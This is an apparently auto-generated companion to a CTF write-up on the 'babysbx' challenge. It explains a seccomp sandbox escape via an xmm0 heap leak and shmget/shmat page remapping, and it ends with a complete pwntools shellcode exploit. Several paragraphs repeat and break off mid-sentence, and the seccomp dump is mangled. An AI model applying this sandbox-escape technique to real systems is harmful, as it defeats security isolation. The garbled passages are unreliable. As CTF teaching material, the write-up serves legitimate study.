# babysbx

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BAC7B0254BD2E42C`
> Repository: nobodyisnobody/write-ups
> Original path: Blackhat.MEA.CTF.Finals.2023/pwn/babysbx/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Blackhat.MEA.CTF.Finals.2023/pwn/babysbx/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Blackhat.MEA.CTF.Finals.2023
**Difficulty:** 

## Description

no source code was provided for this one, but the reverse is quick. Let's have a look at main(): We can see that the main()function map a RWX zone at 0xC0DE000 address with mmap. then with memcpy, it copy a chunk of fixed instructions called prefix in this zone: these instructions will clear all registers before the execution of our shellcode. Then the program read 0xfd8 bytes after the prefix, which is our shellcode. Then it installs a seccomp sandbox, and will jump to the beginning of prefix and execute the register clear instructions before our shellcode. Let's have a look to the seccomp in place: you can see that many syscall are forbidden: open, mmap, mprotect, munmap, pread64, readv, clone, fork, vfork, kill, creat, ptrace, openat, preadv, process_vm_readv, process_vm_writev, execveat, preadv2, clone3 (0x1b3), openat2 (0x1b5) execveis authorized, but only if the filename address po

## Concept

no source code was provided for this one, but the reverse is quick. Let's have a look at main(): We can see that the main()function map a RWX zone at 0xC0DE000 address with mmap. then with memcpy, it copy a chunk of fixed instructions called prefix in this zone: these instructions will clear all registers before the execution of our shellcode. Then the program read 0xfd8 bytes after the prefix, which is our shellcode. Then it installs a seccomp sandbox, and will jump to the beginning of prefix and execute the register clear instructions before our shellcode. Let's have a look to the seccomp in place: you can see that many syscall are forbidden: open, mmap, mprotect, munmap, pread64, readv, clone, fork, vfork, kill, creat, ptrace, openat, preadv, process_vm_readv, process_vm_writev, execveat, preadv2, clone3 (0x1b3), openat2 (0x1b5) execveis authorized, but only if the filename address po

## Objective

Reproduce the documented solution for babysbx and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - The challenge
- 2 - We are blind, so we need a leak..
- 3 - Let's find "/bin/id" string address in .rodata
- 3 - Let's find "/bin/id" string address in .rodata (command 2)

## Tools

python, pwntools, file, docker

## Phases

### analysis: 1 - The challenge

no source code was provided for this one, but the reverse is quick. Let's have a look at main(): We can see that the main()function map a RWX zone at 0xC0DE000 address with mmap. then with memcpy, it copy a chunk of fixed instructions called prefix in this zone: these instructions will clear all registers before the execution of our shellcode. Then the program read 0xfd8 bytes after the prefix, which is our shellcode. Then it installs a seccomp sandbox, and will jump to the beginning of prefix a

```bash
line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x28 0xc000003e  if (A != ARCH_X86_64) goto 0042
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A > 32 # execve(filename, argv, envp)
 0027: 0x15 0x00 0x0e 0x00005605  if (A != 0x5605) goto 0042
 0028: 0x20 0x00 0x00 0x00000010  A = filename # execve(filename, argv, envp)
 0029: 0x15 0x0b 0x0c 0xcc147050  if (A == 0xcc147050) goto 0041 else goto 0042
 0030: 0x15 0x00 0x0a 0x00000000  if (A != read) goto 0041
 0031: 0x20 0x00 0x00 0x00000024  A = count >> 32 # read(fd, buf, count)
 0032: 0x15 0x00 0x09 0x00000000  if (A != 0x0) goto 0042
 0033: 0x20 0x00 0x00 0x00000020  A = count # read(fd, buf, count)
 0034: 0x15 0x00 0x07 0x00000001  if (A != 0x1) goto 0042
 0035: 0x20 0x00 0x00 0x0000001c  A = buf >> 32 # read(fd, buf, count)
 0036: 0x25 0x05 0x00 0x00000000  if (A > 0x0) goto 0042
 0037: 0x15 0x00 0x04 0x00000000  if (A != 0x0) goto 0042
 0038: 0x20 0x00 0x00 0x00000018  A = buf # read(fd, buf, count)
 0039: 0x35 0x00 0x02 0x0c0de000  if (A = 0xc0df000) goto 0042
 0041: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0042: 0x06 0x00 0x00 0x00000000  return KILL
```

### analysis: 2 - We are blind, so we need a leak..

All the registers being cleared before the execution of our shellcode, we need a leak to locate the program in the memory. There are many ways to do this, I have used an old tricks from previous ctf. Libc functions are using xmm registers for many SIMD optimized functions, and you can find many useful addresses in them frequently: heap , libc, program, etc.. in restricted shellcodes often challenge's authors forget to clean them too, that's good for us, so we can find a heap address in xmm0 actu

Documented artifact:
/* leak heap address */
   movd rax, xmm0

### analysis: 3 - Let's find "/bin/id" string address in .rodata

So we have an heap address, and we know that the seccomp rules are stored on heap. And we know that the "/bin/id" address is stored in the seccomp rules in these lines: in two parts, high part , and low part. So we gonna localize the seccomp rules on heap, and leak the "/bin/id" address from them. that"s this part of our shellcode: Now we have the "/bin/id" string address, let's move to next part.

```bash
0027: 0x15 0x00 0x0e 0x00005605  if (A != 0x5605) goto 0042
0028: 0x20 0x00 0x00 0x00000010  A = filename # execve(filename, argv, envp)
0029: 0x15 0x0b 0x0c 0xcc147050  if (A == 0xcc147050) goto 0041 else goto 0042
```

### analysis: 3 - Let's find "/bin/id" string address in .rodata (command 2)

So we have an heap address, and we know that the seccomp rules are stored on heap. And we know that the "/bin/id" address is stored in the seccomp rules in these lines: in two parts, high part , and low part. So we gonna localize the seccomp rules on heap, and leak the "/bin/id" address from them. that"s this part of our shellcode: Now we have the "/bin/id" string address, let's move to next part.

Documented artifact:
movabs rbx, 0x0000000200240015   /* one random seccomp entry value */
   /* search for seccomp on heap */
search:
   cmp [rax],rbx
   jz ok1
   add rax,8
   jmp search
ok1:
   add rax,0xb4			/* move to line 27 were high part is stored */
   mov ebx,dword ptr[rax]
   shl rbx,32
   mov ecx,dword ptr[rax+0x10]
   or rbx,rcx				/* now "/bin/id" address is in rbx */

### analysis: 4 - How to modify the "/bin/id" string.

Well mmap, mprotect, munmap, ptrace are forbidden, how the hell can we write in a read-only zone ? There are different ways to achieve this goal. I've read after the ctf from the author that using mremapsyscall was the intended way. But, a bit like Frank Sinatra, I did it my way... There is another less known way to map (and even remap) memory zone, it's by using shmget, and shmat syscalls. That syscalls are made originally to allocates a System V shared memory segment, to communicate between pr

```c
void *shmat(int shmid, const void *shmaddr, int shmflg);
```

### analysis: 4 - How to modify the "/bin/id" string. (command 2)

Well mmap, mprotect, munmap, ptrace are forbidden, how the hell can we write in a read-only zone ? There are different ways to achieve this goal. I've read after the ctf from the author that using mremapsyscall was the intended way. But, a bit like Frank Sinatra, I did it my way... There is another less known way to map (and even remap) memory zone, it's by using shmget, and shmat syscalls. That syscalls are made originally to allocates a System V shared memory segment, to communicate between pr

Documented artifact:
/* shmget */
   mov edi,1234       /* dumb key, can be any value */
   mov esi,0x400		/* size */
   mov edx,0x3b6     /* IPC_CREATE | 0666  --> read/write access */
   mov eax,29		/* shmget syscall number */
   syscall

   /* remap zone with shmat as rw */
   mov edi,eax		/* identifier returned by shmget */
   mov rsi,r15      /* r15 points to beginning of read-only page containing /bin/id string */
   mov edx, 16384      /* SHM_REMAP flag */
   mov eax,30          /* shmat syscall number */
   syscall

### flag_recovery: 5 - Execute "/readflag" binary

So as we have remap the read-only zone of the binary as RW(read+write), now we can simple overwrite "/bin/id" string and replace it with the "/readflag" string and we have finished, we have escaped the babysbx sandbox. Here is the final exploit. nobodyisnobody still escaping rules...*

```assembly
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("babysbx_patched")
host, port = "blackhat.flagyard.com","31288"
p = remote(host,port)

shellc = asm('''
  /* leak heap address */
   movd rax, xmm0
   movabs rbx, 0x0000000200240015
   /* search for seccomp on heap */
search:
   cmp [rax],rbx
   jz ok1
   add rax,8
   jmp search
ok1:
   add rax,0xb4
   mov ebx,dword ptr[rax]
   shl rbx,32
   mov ecx,dword ptr[rax+0x10]
   or rbx,rcx
   mov r15,rbx
   sub r15,0x50
   /* leak fixed program address */

   /* shmget */
   mov edi,1234
   mov esi,0x400
   mov edx,0x3b6
   mov eax,29
   syscall

   /* remap zone with shmat as rw */
   mov edi,eax
   mov rsi,r15
   mov edx, 16384
   mov eax,30
   syscall

   /* overwrite program name */
   mov rdi,rax
   add rdi,0x50
   mov rbx,cmd[rip]
   mov [rdi],rbx
   mov rbx,cmd+8[rip]
   mov [rdi+8],rbx

   /* execve */
   xor esi,esi
   xor edx,edx
   mov eax,59
   syscall

cmd:
   .string "/readflag"
''')
p.sendafter('shellcode: ', shellc.ljust(0xfd8, b'\x90'))
p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Blackhat.MEA.CTF.Finals.2023/pwn/babysbx/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Blackhat.MEA.CTF.Finals.2023/pwn/babysbx/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
